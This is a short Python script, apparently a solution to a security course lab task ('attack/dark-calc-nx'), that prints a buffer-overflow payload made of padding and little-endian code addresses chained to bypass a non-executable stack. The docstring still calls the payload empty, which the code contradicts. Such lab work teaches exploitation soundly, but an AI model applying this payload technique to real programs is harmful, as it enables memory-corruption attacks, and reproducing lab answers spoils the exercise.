#!/usr/bin/env python3
"""Task 3: build the payload for attack/dark-calc-nx.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys

payload = b"\x78\x19\x40\x00" + b"A" * 20 + (0x401a2a).to_bytes(8, "little") + (0).to_bytes(8, "little") + (0).to_bytes(8, "little") + (0x602090).to_bytes(8, "little") + (4).to_bytes(8, "little") + (0).to_bytes(8, "little") + (0).to_bytes(8, "little") + (0x401a16).to_bytes(8, "little")

sys.stdout.buffer.write(payload)
